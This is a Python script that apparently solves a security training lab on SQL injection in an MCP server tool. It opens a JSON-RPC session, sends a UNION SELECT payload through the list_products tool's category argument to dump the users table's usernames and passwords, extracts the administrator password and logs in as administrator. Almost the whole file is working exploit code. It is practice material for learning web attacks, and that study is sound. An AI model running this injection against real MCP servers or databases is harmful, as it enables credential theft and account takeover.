"""
Lab 01 – SQL injection in an MCP server tool

MCP servers speak JSON-RPC 2.0 over HTTP (POST /mcp).
The list_products tool's category argument is injected into SQL without parameterization.
UNION attack dumps the users table (username, password columns).
"""

import requests
import json

LAB_HOST = "0a18006c03b2d0e0823de4d50088007c.web-security-academy.net"
BASE_URL = f"https://{LAB_HOST}"
MCP_URL = f"{BASE_URL}/mcp"

HEADERS = {
    "Content-Type": "application/json",
    "Accept": "application/json, text/event-stream",
}


def mcp(session, method, params, req_id):
    body = {"jsonrpc": "2.0", "id": req_id, "method": method, "params": params}
    r = session.post(MCP_URL, headers=HEADERS, json=body)
    return r.json()


def login(session, username, password):
    r = session.get(f"{BASE_URL}/login")
    csrf = r.text.split('name="csrf" value="')[1].split('"')[0]
    session.post(
        f"{BASE_URL}/login",
        data={"csrf": csrf, "username": username, "password": password},
    )
    return "Log out" in session.get(f"{BASE_URL}/my-account").text


if __name__ == "__main__":
    s = requests.Session()

    # Step 1: initialize MCP session
    mcp(s, "initialize", {
        "protocolVersion": "2025-06-18",
        "capabilities": {},
        "clientInfo": {"name": "repeater", "version": "1.0"},
    }, 1)
    print("[+] MCP session initialized")

    # Step 2: list tools
    tools = mcp(s, "tools/list", {}, 2)
    print("[+] Tools:", [t["name"] for t in tools["result"]["tools"]])

    # Step 3: UNION injection
    result = mcp(s, "tools/call", {
        "name": "list_products",
        "arguments": {"category": "' UNION SELECT username, password FROM users--"},
    }, 3)

    rows = json.loads(result["result"]["content"][0]["text"])
    print("[+] Dumped users:")
    for row in rows:
        print(f"    {row['name']} : {row['description']}")

    admin_pw = next(r["description"] for r in rows if r["name"] == "administrator")
    print(f"[+] Administrator password: {admin_pw}")

    # Step 4: log in
    if login(s, "administrator", admin_pw):
        print("[+] Logged in as administrator — lab solved!")
    else:
        print("[-] Login failed")
